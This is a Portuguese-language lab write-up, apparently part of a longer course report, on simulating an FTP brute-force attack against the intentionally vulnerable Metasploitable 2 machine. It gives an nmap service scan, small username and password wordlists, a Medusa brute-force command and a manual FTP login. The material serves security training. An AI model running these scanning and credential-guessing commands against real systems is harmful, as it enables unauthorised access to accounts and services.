# 3. FTP – Simulação de força bruta
## 3.1. Identificação do serviço FTP

**Objetivo:** Identificar se o serviço FTP está ativo na máquina vulnerável Metasploitable 2.
**Comando utilizado:**
```bash
nmap -sV -p 21,22,80,445,139 ip_metasploitable
```
**Parâmetros:**
- `-sV`: identifica versões dos serviços.
- `-p`: especifica as portas que serão verificadas.

## 3.2. Criação das wordlists
Foram criadas listas simples de usuários e senhas para utilização no ambiente controlado.

**Arquivos utilizados:**
- `users.txt`: lista de usuários de teste.
- `pass.txt`: lista de senhas de teste.
```bash
echo -e 'user\nmsfadmin\nadmin\nroot' > users.txt 
echo -e '123456\npassword\nqwerty\nmsfadmin' > pass.txt
```

## 3.3. Simulação de autenticação com Medusa
```bash
medusa -h ip_metasploitable -U users.txt -P pass.txt -M ftp -t 6
```
**Parâmetros estudados:**
- `-h`: identifica o host de destino.
- `-M`: identifica o módulo do serviço.
- `-t`: configura o número de tarefas simultâneas.

## 3.4. Validação do acesso
Após os testes, foi realizada a verificação manual da autenticação no serviço FTP, utilizando as credenciais de laboratório identificadas.
```bash
ftp ip_metasploitable
```
